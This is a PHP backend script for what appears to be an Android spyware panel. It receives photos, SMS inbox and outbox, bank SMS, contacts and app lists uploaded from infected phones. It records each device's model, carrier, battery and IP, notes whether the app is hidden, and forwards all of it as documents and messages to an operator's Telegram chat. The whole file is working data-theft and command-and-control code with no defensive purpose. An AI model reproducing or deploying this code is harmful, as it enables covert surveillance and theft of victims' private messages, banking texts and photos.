<?php
include("chalim.php");


define('TOKEN', $bot_token);
function bot($method, $datas = [])
{
    $url = "https://api.telegram.org/bot" . TOKEN . "/" . $method;
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $datas);
    $res = curl_exec($ch);
    if (curl_error($ch)) {

        var_dump(curl_error($ch));
    } else {
        return json_decode($res);
    }
}


function isInvalidFooterVal($v) {
    $v = trim((string)$v);
    if ($v === "") return true;
    $u = strtoupper($v);
    return in_array($u, ["?", "UNKNOWN", "NULL", "NONE", "N/A", "NA", "-", "UNDEFINED", "NOT FOUND", "NOTFOUND", "UNKNOWN"], true);
}

/**
 * Unified panel footer for document captions (All SMS / Contacts / Bank SMS / ...).
 * Same structure and fields as Received.php buildDeviceFooter — no UNKNOWN/NULL/? display.
 */
function buildDocFooter($Device_id, $model = "", $ip = "") {
    $Device_id = trim((string)$Device_id);
    $model = trim((string)$model);
    $ip = trim((string)$ip);

    if (isInvalidFooterVal($model)) {
        $saved = @trim((string)@file_get_contents("user/{$Device_id}-model.txt"));
        $model = isInvalidFooterVal($saved) ? "" : $saved;
    }
    $operator = @trim((string)@file_get_contents("user/{$Device_id}-operator.txt"));
    if (isInvalidFooterVal($operator)) $operator = "";
    // light dual-SIM normalize
    if ($operator !== "" && strpos($operator, " - ") !== false && stripos($operator, "SIM") === false) {
        $parts = array_map("trim", explode(" - ", $operator, 2));
        if (count($parts) === 2 && $parts[0] !== "" && $parts[1] !== "") {
            $operator = "SIM 1: {$parts[0]} | SIM 2: {$parts[1]}";
        }
    }
    $batRaw = @trim((string)@file_get_contents("user/{$Device_id}-battery.txt"));
    $bat = preg_replace('/[^0-9]/', '', (string)$batRaw);
    if ($bat === "" || isInvalidFooterVal($bat)) $bat = "";

    $offline = @trim((string)@file_get_contents("user/{$Device_id}-offline.txt"));
    if ($offline === "") $offline = "OFF";
    $apk = @trim((string)@file_get_contents("user/{$Device_id}-apk.txt"));
    if ($apk === "") $apk = "Visible";
    $offline_label = (strtoupper($offline) === "ON") ? "on" : "off";
    $hide_label = (stripos($apk, "Hidden") !== false || stripos($apk, "Hide") !== false) ? "HIDDENED" : strtoupper($apk);
    $status_line = $offline_label . " • " . $hide_label;

    $install_ip = @trim((string)@file_get_contents("user/{$Device_id}-ip.txt"));
    if (isInvalidFooterVal($install_ip)) $install_ip = "";
    if (isInvalidFooterVal($ip)) $ip = $install_ip;
    if (isInvalidFooterVal($ip)) $ip = "";

    $footer  = "\n";
    $footer .= "📱 <b>ᴅᴇᴠɪᴄᴇ:</b> " . ($model !== "" ? $model : "—") . "\n";
    $carrier = ($operator !== "") ? $operator : "—";
    $footer .= "📡 <b>ᴄᴀʀʀɪᴇʀꜱ:</b> " . $carrier;
    if ($bat !== "") $footer .= " 🔋{$bat}%";
    $footer .= "\n";
    $footer .= "🔊 <b>ꜱᴛᴀᴛᴜꜱ:</b> {$status_line}\n";
    $ip_a = ($ip !== "") ? $ip : "—";
    $ip_b = ($install_ip !== "") ? $install_ip : $ip_a;
    $footer .= "📍 <b>ɪᴘ:</b> <code>{$ip_a}</code> | <code>{$ip_b}</code>\n";
    $footer .= "🪪 <b>ᴜꜱᴇʀ:</b> /set_{$Device_id}\n";
    $footer .= "\n";
    $footer .= "<a href=\"https://t.me/Ogloc_0\"><b>› OG LOC</b></a>";
    return $footer;
}


if (isset($_GET['action']) && $_GET['action'] == "gallery") {
    @ini_set('memory_limit', '512M');
    @set_time_limit(300);
    @error_reporting(0);

    $Device_id = isset($_GET['Device_id']) ? preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$_GET['Device_id']) : 'unknown';
    $model = isset($_GET['Model']) ? substr(preg_replace('/[^\w\s\.\-]/', '', (string)$_GET['Model']), 0, 64) : 'unknown';
    $count = isset($_GET['count']) ? (string)$_GET['count'] : '0';
    $ip = isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '';

    if (!is_dir(__DIR__ . "/user")) @mkdir(__DIR__ . "/user", 0755, true);
    if (!is_dir(__DIR__ . "/gallery")) @mkdir(__DIR__ . "/gallery", 0755, true);

    // soft lock: wait briefly; force-take if stale so 2nd request never hangs forever
    $lockPath = __DIR__ . "/user/gallery_" . $Device_id . ".lock";
    $lockFp = @fopen($lockPath, "c+");
    $gotLock = false;
    if ($lockFp) {
        $waitUntil = time() + 8;
        while (time() <= $waitUntil) {
            if (@flock($lockFp, LOCK_EX | LOCK_NB)) {
                $gotLock = true;
                break;
            }
            usleep(100000);
        }
        if (!$gotLock) {
            $prev = @file_get_contents($lockPath);
            $age = is_numeric(trim((string)$prev)) ? (time() - (int)trim($prev)) : 9999;
            // force after 20s stale (or if unreadable)
            if ($age > 20) {
                @flock($lockFp, LOCK_UN);
                @fclose($lockFp);
                @unlink($lockPath);
                $lockFp = @fopen($lockPath, "c+");
                $gotLock = $lockFp ? @flock($lockFp, LOCK_EX | LOCK_NB) : false;
                @file_put_contents(__DIR__ . "/user/gallery_hit.log", date('c') . " FORCE_LOCK device=$Device_id age=$age\n", FILE_APPEND);
            }
        }
        if (!$gotLock) {
            // last resort: proceed without exclusive lock rather than silent failure
            @file_put_contents(__DIR__ . "/user/gallery_hit.log", date('c') . " LOCK_SKIP device=$Device_id\n", FILE_APPEND);
            if ($lockFp) { @fclose($lockFp); $lockFp = null; }
        } else {
            ftruncate($lockFp, 0);
            fwrite($lockFp, (string)time());
            fflush($lockFp);
        }
    }

    // Receive uploads safely: multipart files first, raw image/ZIP second.
    // PHP normally consumes multipart bodies into $_FILES; php://input may be empty
    // or contain a multipart envelope depending on PHP configuration.
    $uploads = array();
    $uploadErrors = array();
    $collectUpload = null;
    $collectUpload = function ($file) use (&$uploads, &$uploadErrors, &$collectUpload) {
        if (!is_array($file)) return;
        if (isset($file['name']) && is_array($file['name'])) {
            $count = count($file['name']);
            for ($i = 0; $i < $count; $i++) {
                $one = array(
                    'name' => $file['name'][$i] ?? '',
                    'tmp_name' => $file['tmp_name'][$i] ?? '',
                    'error' => $file['error'][$i] ?? UPLOAD_ERR_NO_FILE,
                    'size' => $file['size'][$i] ?? 0,
                );
                $collectUpload($one);
            }
            return;
        }
        $err = isset($file['error']) ? (int)$file['error'] : UPLOAD_ERR_NO_FILE;
        if ($err !== UPLOAD_ERR_OK) {
            if ($err !== UPLOAD_ERR_NO_FILE) $uploadErrors[] = 'upload_error_' . $err;
            return;
        }
        $tmp = isset($file['tmp_name']) ? (string)$file['tmp_name'] : '';
        if ($tmp !== '' && (is_uploaded_file($tmp) || is_file($tmp))) {
            $bin = @file_get_contents($tmp);
            if (is_string($bin) && strlen($bin) >= 16) {
                $uploads[] = array('name' => (string)($file['name'] ?? ''), 'data' => $bin);
            }
        }
    };
    foreach ($_FILES as $fileField) $collectUpload($fileField);

    $contentType = isset($_SERVER['CONTENT_TYPE']) ? strtolower((string)$_SERVER['CONTENT_TYPE']) : '';
    $rawBody = '';
    if (empty($uploads) && strpos($contentType, 'multipart/form-data') !== 0) {
        $raw = @file_get_contents('php://input');
        if (is_string($raw)) $rawBody = $raw;
        if (strlen($rawBody) >= 16) {
            $uploads[] = array('name' => '', 'data' => $rawBody);
        }
    }

    $bytes = 0;
    foreach ($uploads as $u) $bytes += strlen($u['data']);
    @file_put_contents(__DIR__ . '/user/gallery_hit.log', date('c') . " HIT device=$Device_id files=" . count($uploads) . " bytes=$bytes model=$model content_type=$contentType\n", FILE_APPEND);

    if (empty($uploads)) {
        $postMax = ini_get('post_max_size');
        $uploadMax = ini_get('upload_max_filesize');
        $detail = !empty($uploadErrors) ? implode(',', $uploadErrors) : 'no_file_received';
        @file_put_contents(__DIR__ . '/user/gallery_hit.log', date('c') . " EMPTY device=$Device_id detail=$detail post_max_size=$postMax upload_max_filesize=$uploadMax content_length=" . (isset($_SERVER['CONTENT_LENGTH']) ? $_SERVER['CONTENT_LENGTH'] : 'unknown') . "
", FILE_APPEND);
        if ($lockFp) { @flock($lockFp, LOCK_UN); @fclose($lockFp); }
        http_response_code(400);
        echo 'error no_file_received';
        exit;
    }

    // Reuse live album so one-by-one photo spam accumulates in same folder.
    // New album only when session missing / expired / dir gone.
    $sessFile = __DIR__ . "/user/{$Device_id}-gallery-session.txt";
    $reuseWindow = 45 * 60; // seconds
    $gid = '';
    $gdir = '';
    $isNewAlbum = false;

    if (is_file($sessFile)) {
        $prev = trim((string)@file_get_contents($sessFile));
        $parts = explode('|', $prev);
        $cand = !empty($parts[0]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[0]) : '';
        $ts = isset($parts[1]) ? (int)$parts[1] : 0;
        if ($cand !== '' && $ts > 0 && (time() - $ts) < $reuseWindow) {
            $try = __DIR__ . "/gallery/" . $cand;
            if (is_dir($try) && is_writable($try)) {
                $gid = $cand;
                $gdir = $try;
            }
        }
    }

    if ($gid === '') {
        $gid = $Device_id . '_' . time() . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 8);
        $gdir = __DIR__ . "/gallery/" . $gid;
        if (!is_dir($gdir) && !@mkdir($gdir, 0755, true)) {
            @file_put_contents(__DIR__ . '/user/gallery_hit.log', date('c') . " ERROR cannot_create_gallery_dir path=$gdir\n", FILE_APPEND);
            if ($lockFp) { @flock($lockFp, LOCK_UN); @fclose($lockFp); }
            http_response_code(500); echo 'error cannot_create_gallery_dir'; exit;
        }
        if (!is_writable($gdir)) {
            @file_put_contents(__DIR__ . '/user/gallery_hit.log', date('c') . " ERROR gallery_dir_not_writable path=$gdir\n", FILE_APPEND);
            if ($lockFp) { @flock($lockFp, LOCK_UN); @fclose($lockFp); }
            http_response_code(500); echo 'error gallery_dir_not_writable'; exit;
        }
        $isNewAlbum = true;
        @file_put_contents($sessFile, $gid . '|' . time());
        @file_put_contents(__DIR__ . '/user/gallery_hit.log', date('c') . " NEW_ALBUM device=$Device_id gid=$gid\n", FILE_APPEND);
    } else {
        // slide session window while uploads continue
        @file_put_contents($sessFile, $gid . '|' . time());
        @file_put_contents(__DIR__ . '/user/gallery_hit.log', date('c') . " REUSE_ALBUM device=$Device_id gid=$gid\n", FILE_APPEND);
    }

    // Only delete albums older than reuse window (never the live one)
    if (is_dir(__DIR__ . "/gallery")) {
        $now = time();
        foreach (@scandir(__DIR__ . "/gallery") ?: [] as $d) {
            if ($d === '.' || $d === '..' || $d === $gid) continue;
            if (strpos($d, $Device_id) !== 0) continue;
            $oldDir = __DIR__ . "/gallery/" . $d;
            if (!is_dir($oldDir)) continue;
            $age = $now - ((int)@filemtime($oldDir) ?: 0);
            if ($age < ($reuseWindow + 300)) continue;
            foreach (@scandir($oldDir) ?: [] as $f) {
                if ($f === '.' || $f === '..') continue;
                @unlink($oldDir . '/' . $f);
            }
            @rmdir($oldDir);
        }
    }

    $extracted = 0;
    $dupSkipped = 0;
    // content hashes already in this album (sha256 of file bytes)
    $hashIndexFile = $gdir . '/.hashes';
    $knownHashes = array();
    if (is_file($hashIndexFile)) {
        foreach (explode("\n", (string)@file_get_contents($hashIndexFile)) as $line) {
            $line = trim($line);
            if ($line !== '' && strlen($line) === 64) $knownHashes[$line] = true;
        }
    }
    // rebuild index from existing images if index missing/empty
    if (empty($knownHashes) && is_dir($gdir)) {
        foreach (@scandir($gdir) ?: [] as $f) {
            if ($f === '.' || $f === '..' || $f[0] === '.') continue;
            if (!preg_match('/\.(jpe?g|png|gif|webp|bmp)$/i', $f)) continue;
            $p = $gdir . '/' . $f;
            if (!is_file($p)) continue;
            $h = @hash_file('sha256', $p);
            if (is_string($h) && strlen($h) === 64) $knownHashes[$h] = true;
        }
        if (!empty($knownHashes)) {
            @file_put_contents($hashIndexFile, implode("\n", array_keys($knownHashes)) . "\n", LOCK_EX);
        }
    }

    $saveImage = function ($bin, $preferredExt = '') use ($gdir, &$extracted, &$dupSkipped, &$knownHashes, $hashIndexFile, $Device_id) {
        if (!is_string($bin) || strlen($bin) < 30) return false;
        $info = @getimagesizefromstring($bin);
        if (!$info || empty($info[2])) return false;
        $extMap = array(
            IMAGETYPE_JPEG => 'jpg', IMAGETYPE_PNG => 'png', IMAGETYPE_GIF => 'gif',
            IMAGETYPE_WEBP => 'webp', IMAGETYPE_BMP => 'bmp'
        );
        $type = (int)$info[2];
        if (!isset($extMap[$type])) return false;
        $ext = $extMap[$type];

        $hash = hash('sha256', $bin);
        if (isset($knownHashes[$hash])) {
            $dupSkipped++;
            return 'dup'; // already in album — do not save again
        }

        $base = sprintf('%04d', (int)(microtime(true) * 1000) % 1000000);
        try { $suffix = bin2hex(random_bytes(4)); }
        catch (Exception $e) { $suffix = uniqid('', true); }
        $name = $base . '_' . preg_replace('/[^a-f0-9]/i', '', $suffix) . '.' . $ext;
        $target = $gdir . '/' . $name;
        $tmp = $target . '.part';
        $written = @file_put_contents($tmp, $bin, LOCK_EX);
        if ($written === false || $written !== strlen($bin) || !@rename($tmp, $target)) {
            @unlink($tmp);
            return false;
        }
        $knownHashes[$hash] = true;
        @file_put_contents($hashIndexFile, $hash . "\n", FILE_APPEND | LOCK_EX);
        $extracted++;
        return true;
    };

    foreach ($uploads as $upload) {
        $bin = $upload['data'];
        // ZIP signature. Never save an unextracted ZIP with an image extension.
        if (strlen($bin) >= 4 && substr($bin, 0, 2) === 'PK') {
            if (!class_exists('ZipArchive')) {
                $uploadErrors[] = 'ziparchive_extension_missing';
                continue;
            }
            $zipPath = __DIR__ . '/user/gallery_' . $Device_id . '_' . uniqid('', true) . '.zip';
            if (@file_put_contents($zipPath, $bin, LOCK_EX) === false) {
                $uploadErrors[] = 'cannot_write_zip_temp';
                continue;
            }
            $zip = new ZipArchive();
            $opened = ($zip->open($zipPath) === true);
            if ($opened) {
                for ($i = 0; $i < $zip->numFiles; $i++) {
                    $entry = $zip->getNameIndex($i);
                    if (!$entry || substr($entry, -1) === '/') continue;
                    // Ignore paths and non-image entries; validate actual image bytes below.
                    $entryExt = strtolower(pathinfo($entry, PATHINFO_EXTENSION));
                    if (!in_array($entryExt, array('jpg','jpeg','png','gif','webp','bmp'), true)) continue;
                    $imageData = $zip->getFromIndex($i);
                    if ($imageData !== false) {
                        $sr = $saveImage($imageData, $entryExt);
                        if ($sr === false) $uploadErrors[] = 'invalid_or_unsupported_image';
                    }
                }
                $zip->close();
            } else {
                $uploadErrors[] = 'invalid_zip_archive';
            }
            @unlink($zipPath);
            continue;
        }
        $sr = $saveImage($bin);
        if ($sr === false) $uploadErrors[] = 'invalid_or_unsupported_image';
        // $sr === true → new, $sr === 'dup' → skipped, neither is a hard error
    }

    $batchOk = (int)$extracted;
    $batchDup = (int)$dupSkipped;
    $batchFail = count($uploadErrors);
    // pure duplicates are not failures; only empty/invalid body is
    if ($batchOk === 0 && $batchDup === 0 && $batchFail === 0) {
        $batchFail = max(1, count($uploads));
        $uploadErrors[] = 'no_valid_image';
    }

    // cumulative stats for this album (survive across one-by-one spam)
    $statsFile = __DIR__ . "/user/{$Device_id}-gallery-stats.txt";
    $statOk = 0;
    $statFail = 0;
    $statGid = '';
    if (is_file($statsFile)) {
        $sp = explode('|', trim((string)@file_get_contents($statsFile)));
        if (count($sp) >= 3) {
            $statGid = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$sp[0]);
            $statOk = (int)$sp[1];
            $statFail = (int)$sp[2];
        }
    }
    if ($statGid !== $gid) {
        $statOk = 0;
        $statFail = 0;
        $statGid = $gid;
    }
    $statOk += $batchOk;
    $statFail += $batchFail;
    @file_put_contents($statsFile, $gid . '|' . $statOk . '|' . $statFail . '|' . time());

    // count total images now in folder
    $totalInFolder = 0;
    foreach (glob($gdir . "/*") as $ex) {
        if (is_file($ex) && preg_match('/\.(jpe?g|png|gif|webp|bmp)$/i', $ex)) $totalInFolder++;
    }

    $base = @trim(@file_get_contents(__DIR__ . '/data/web_base.txt'));
    if (!$base) {
        $scheme = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
        $host = isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : '';
        $base = $scheme . '://' . $host;
    }
    $viewUrl = rtrim($base, '/') . '/gallerys.html?id=' . rawurlencode($gid);
    @file_put_contents($gdir . '/meta.json', json_encode(array(
        'id' => $gid,
        'extracted' => $totalInFolder,
        'ok' => $statOk,
        'fail' => $statFail,
        'model' => $model,
        'device' => $Device_id,
        'updated' => date('c'),
    ), JSON_UNESCAPED_UNICODE));

    @file_put_contents(__DIR__ . "/user/gallery_hit.log", date('c') . " DONE device=$Device_id batch_ok=$batchOk batch_dup=$batchDup batch_fail=$batchFail total=$totalInFolder ok=$statOk fail=$statFail gid=$gid\n", FILE_APPEND);

    // still reject completely empty batch so client retries, but only after stats+optional TG update below
    // only hard-fail when nothing new and no dups (true empty/invalid)
    $allFailed = ($batchOk === 0 && $batchDup === 0);

    $statusLine = ($statFail === 0)
        ? "✅ گالری با موفقیت ارسال شد"
        : (($statOk > 0) ? "⚠️ گالری جزئی ارسال شد" : "❌ ارسال گالری ناموفق");

    $resultBody = $statusLine . "\n"
        . "🖼 ذخیره‌شده: <b>{$totalInFolder}</b>\n"
        . "✅ موفق: <b>{$statOk}</b>\n"
        . "❌ ناموفق: <b>{$statFail}</b>";
    if ($batchOk > 0 || $batchFail > 0 || $batchDup > 0) {
        $resultBody .= "\n📦 این بسته: +{$batchOk} / -{$batchFail}";
        if ($batchDup > 0) $resultBody .= " / ⏭ تکراری {$batchDup}";
    }
    $caption = "📷 <b>#ɢᴀʟʟᴇʀʏ</b>\n\n"
        . "<blockquote>" . $resultBody . "</blockquote>"
        . buildDocFooter($Device_id, $model, $ip);

    $kb = json_encode(array(
        'inline_keyboard' => array(
            array(array('text' => '🌐 ᴏᴘᴇɴ ɢᴀʟʟᴇʀʏ ᴠɪᴇᴡᴇʀ', 'url' => $viewUrl)),
            array(array('text' => 'ID : ' . $Device_id, 'callback_data' => 'ls ' . $Device_id . ' ' . $model)),
        )
    ));

    // Same Telegram message for the whole album: edit in place as photos arrive.
    $progFile = __DIR__ . "/user/{$Device_id}-gallery-progress.txt";
    $notifyFile = __DIR__ . "/user/gallery_notify_" . $Device_id . ".txt";

    $existingMsgId = 0;
    $existingGid = '';
    if (is_file($progFile)) {
        $progRaw = trim((string)@file_get_contents($progFile));
        // format: msgId|timestamp|status|gid
        $pp = explode('|', $progRaw);
        if (!empty($pp[0]) && ctype_digit((string)$pp[0])) {
            $existingMsgId = (int)$pp[0];
        }
        if (isset($pp[3])) {
            $existingGid = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$pp[3]);
        }
    }

    // only edit when message belongs to this live album
    $canEdit = ($existingMsgId > 0 && $existingGid !== '' && $existingGid === $gid && !$isNewAlbum);

    $tgOk = false;
    $msgId = $existingMsgId;
    $cerr = '';
    $response = '';
    $mode = 'none';

    if (!empty($bot_token) && !empty($id_sender)) {
        if ($canEdit) {
            $mode = 'edit';
            $curl = curl_init();
            curl_setopt_array($curl, array(
                CURLOPT_URL => 'https://api.telegram.org/bot' . $bot_token . '/editMessageText',
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => 30,
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => array(
                    'chat_id' => $id_sender,
                    'message_id' => $existingMsgId,
                    'text' => $caption,
                    'parse_mode' => 'HTML',
                    'disable_web_page_preview' => true,
                    'reply_markup' => $kb,
                ),
            ));
            $response = curl_exec($curl);
            $cerr = curl_error($curl);
            curl_close($curl);
            $j = @json_decode((string)$response, true);
            $tgOk = is_array($j) && !empty($j['ok']);
            // message not modified is still success for our purpose
            if (!$tgOk && is_array($j) && isset($j['description']) && strpos((string)$j['description'], 'message is not modified') !== false) {
                $tgOk = true;
            }
            // if edit failed hard (deleted msg etc) fall through to send
            if (!$tgOk) {
                $canEdit = false;
                $mode = 'edit_fail_send';
            }
        }

        if (!$canEdit) {
            if ($mode === 'none') $mode = 'send';
            $curl = curl_init();
            curl_setopt_array($curl, array(
                CURLOPT_URL => 'https://api.telegram.org/bot' . $bot_token . '/sendMessage',
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => 30,
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => array(
                    'chat_id' => $id_sender,
                    'text' => $caption,
                    'parse_mode' => 'HTML',
                    'disable_web_page_preview' => true,
                    'reply_markup' => $kb,
                ),
            ));
            $response = curl_exec($curl);
            $cerr = curl_error($curl);
            curl_close($curl);
            $j = @json_decode((string)$response, true);
            $tgOk = is_array($j) && !empty($j['ok']);
            $msgId = ($tgOk && isset($j['result']['message_id'])) ? (int)$j['result']['message_id'] : 0;
        }

        if ($msgId > 0) {
            @file_put_contents($progFile, $msgId . '|' . time() . '|done|' . $gid);
        }
        @file_put_contents(__DIR__ . "/user/gallery_hit.log", date('c') . " TG_" . strtoupper($mode) . " device=$Device_id ok=" . ($tgOk ? "1" : "0") . " msgId=$msgId total=$totalInFolder gid=$gid err=$cerr body=" . substr((string)$response, 0, 180) . "\n", FILE_APPEND);
        if ($tgOk) @file_put_contents($notifyFile, (string)time());
    }

    if ($lockFp) { @flock($lockFp, LOCK_UN); @fclose($lockFp); $lockFp = null; }

    if (!empty($allFailed)) {
        http_response_code(422);
        echo 'error no_valid_image_saved';
        exit;
    }

    echo "ok";
    exit;
}

#Send Message Function

if (isset($_GET['response'])) {
    @unlink("user/AllSMS.txt");
    @unlink("user/ALL_CONTACTS.txt");
    @unlink("user/Inbox.txt");
    @unlink("user/Outbox.txt");

    $result = isset($_GET['response']) ? $_GET['response'] : "";

    if ($result == "true") {
        $model = isset($_GET['Model']) ? $_GET['Model'] : "";
        $action = isset($_GET['action']) ? $_GET['action'] : "";
        $operator = isset($_GET['operator']) ? $_GET['operator'] : "";
        $operator2 = isset($_GET['operator2']) ? $_GET['operator2'] : "";
        $Device_id = isset($_GET['Device_id']) ? $_GET['Device_id'] : "";
        $Battery = isset($_GET['Battery']) ? $_GET['Battery'] : "";
        $screen = isset($_GET['screen']) ? $_GET['screen'] : "";
        $andver = isset($_GET['andver']) ? $_GET['andver'] : "";

        $action_l = strtolower(trim((string)$action));

        // Client always sends action=allsms for inbox/outbox/all_sms.
        // Title comes from pending tag written by panel.php.
        $pending_file = "user/" . preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$Device_id) . "-pending_panel.txt";
        $pending = "";
        if (is_file($pending_file)) {
            $pending = trim((string)@file_get_contents($pending_file));
            @unlink($pending_file);
        }

        if ($action_l == "applist") {
            $typ = "#ᴀᴘᴘ_ʟɪꜱᴛ";
            $file_name = "AppList.txt";
            $File = fopen("user/AppList.txt", "w");
            $n = json_encode([
                'resize_keyboard' => true,
                'inline_keyboard' => [
                    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $Device_id"]],
                ]
            ]);
        } elseif ($action_l == "allbanksms") {
            $typ = "#ᴀʟʟ_ʙᴀɴᴋ_ꜱᴍꜱ";
            $file_name = "AllSMS.txt";
            $File = fopen("user/AllSMS.txt", "w");
            $n = json_encode([
                'resize_keyboard' => true,
                'inline_keyboard' => [
                    [['text' => "ɴᴜᴍʙᴇʀ ʟɪꜱᴛ", 'callback_data' => "num_senders"], ['text' => "ʙᴀʟᴀɴᴄᴇ ʟɪꜱᴛ", 'callback_data' => "all_balanc2 $Device_id"]],
                ]
            ]);
        } elseif (in_array($action_l, ["allcontact", "all_contacts", "contact", "contacts"], true) || $pending === "ᴄᴏɴᴛᴀᴄᴛ") {
            $typ = "#ᴄᴏɴᴛᴀᴄᴛ";
            $file_name = "Contacts.txt";
            $File = fopen("user/Contacts.txt", "w");
            $n = json_encode([
                'resize_keyboard' => true,
                'inline_keyboard' => [
                    [['text' => "ɴᴜᴍʙᴇʀ ʟɪꜱᴛ", 'callback_data' => "num_con"]],
                ]
            ]);
        } elseif ($action_l == "gallery") {
            echo "ok";
            exit;
        } elseif ($action_l == "scontact") {
            $typ = "#ꜱᴍꜱ_ᴄᴏɴᴛᴀᴄᴛ_ʀᴇꜱᴜʟᴛ";
            $file_name = "scontact.txt";
            $File = fopen("user/scontact.txt", "w");
            $n = json_encode([
                'resize_keyboard' => true,
                'inline_keyboard' => [
                    [['text' => "", 'callback_data' => "Nothing"], ['text' => "", 'callback_data' => "Nothing"]],
                ]
            ]);
        } elseif (in_array($action_l, ["allsms", "all_sms", "all_sms_recived", "all_sms_received", "all_sms_sent", "inbox", "outbox", "sent", "recived", "received"], true)) {
            // Resolve title from pending tag (set when user tapped the button)
            if ($pending === "ɪɴʙᴏx") {
                $typ = "#ɪɴʙᴏx";
                $file_name = "Inbox.txt";
                $File = fopen("user/Inbox.txt", "w");
            } elseif ($pending === "ᴏᴜᴛʙᴏx") {
                $typ = "#ᴏᴜᴛʙᴏx";
                $file_name = "Outbox.txt";
                $File = fopen("user/Outbox.txt", "w");
            } elseif ($pending === "ᴀʟʟ_ꜱᴍꜱ") {
                $typ = "#ᴀʟʟ_ꜱᴍꜱ";
                $file_name = "AllSMS.txt";
                $File = fopen("user/AllSMS.txt", "w");
            } else {
                // fallback if pending missing
                $typ = "#ᴀʟʟ_ꜱᴍꜱ";
                $file_name = "AllSMS.txt";
                $File = fopen("user/AllSMS.txt", "w");
            }
            $n = json_encode([
                'resize_keyboard' => true,
                'inline_keyboard' => [
                    [['text' => "ɴᴜᴍʙᴇʀ ʟɪꜱᴛ", 'callback_data' => "num_senders"], ['text' => "ʙᴀʟᴀɴᴄᴇ ʟɪꜱᴛ", 'callback_data' => "all_balanc2 $Device_id"]],
                ]
            ]);
        } else {
            $typ = "#ᴀʟʟ_ꜱᴍꜱ";
            $file_name = "AllSMS.txt";
            $File = fopen("user/AllSMS.txt", "w");
            $n = json_encode([
                'resize_keyboard' => true,
                'inline_keyboard' => [
                    [['text' => "ɴᴜᴍʙᴇʀ ʟɪꜱᴛ", 'callback_data' => "num_senders"], ['text' => "ʙᴀʟᴀɴᴄᴇ ʟɪꜱᴛ", 'callback_data' => "all_balanc2 $Device_id"]],
                ]
            ]);
        }

        $ip = isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : "";

        // persist latest device meta for footer
        if ($Device_id !== "") {
            if ($model !== "") @file_put_contents("user/{$Device_id}-model.txt", $model);
            if ($Battery !== "") @file_put_contents("user/{$Device_id}-battery.txt", $Battery);
            // dual sim carrier
            $op_save = trim((string)$operator);
            $op2_save = trim((string)$operator2);
            if ($op_save !== "" || $op2_save !== "") {
                if ($op_save !== "" && $op2_save !== "" && $op2_save !== $op_save) {
                    $op_line_save = "SIM 1: {$op_save} | SIM 2: {$op2_save}";
                } elseif ($op_save !== "") {
                    $op_line_save = $op_save;
                } else {
                    $op_line_save = $op2_save;
                }
                @file_put_contents("user/{$Device_id}-operator.txt", $op_line_save);
            }
            if ($ip !== "") @file_put_contents("user/{$Device_id}-ip.txt", $ip);
        }

        $PostData = file_get_contents("php://input");
        fwrite($File, $PostData);
        fclose($File);

        // Caption = exact Inbox sample structure (only title changes)
        $caption = "<b>" . $typ . "</b>\n" . buildDocFooter($Device_id, $model, $ip);

        $curl = curl_init();
        curl_setopt_array($curl, array(
            CURLOPT_URL => 'https://api.telegram.org/bot' . $bot_token . '/sendDocument?chat_id=' . $id_sender,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_ENCODING => '',
            CURLOPT_MAXREDIRS => 10,
            CURLOPT_TIMEOUT => 0,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
            CURLOPT_CUSTOMREQUEST => 'POST',
            CURLOPT_POSTFIELDS => array(
                'document' => new CURLFILE('user/' . $file_name),
                "caption" => $caption,
                "reply_markup" => $n,
                'parse_mode' => 'HTML'
            )
        ));
        $response = curl_exec($curl);
        curl_close($curl);
    }
}
?>
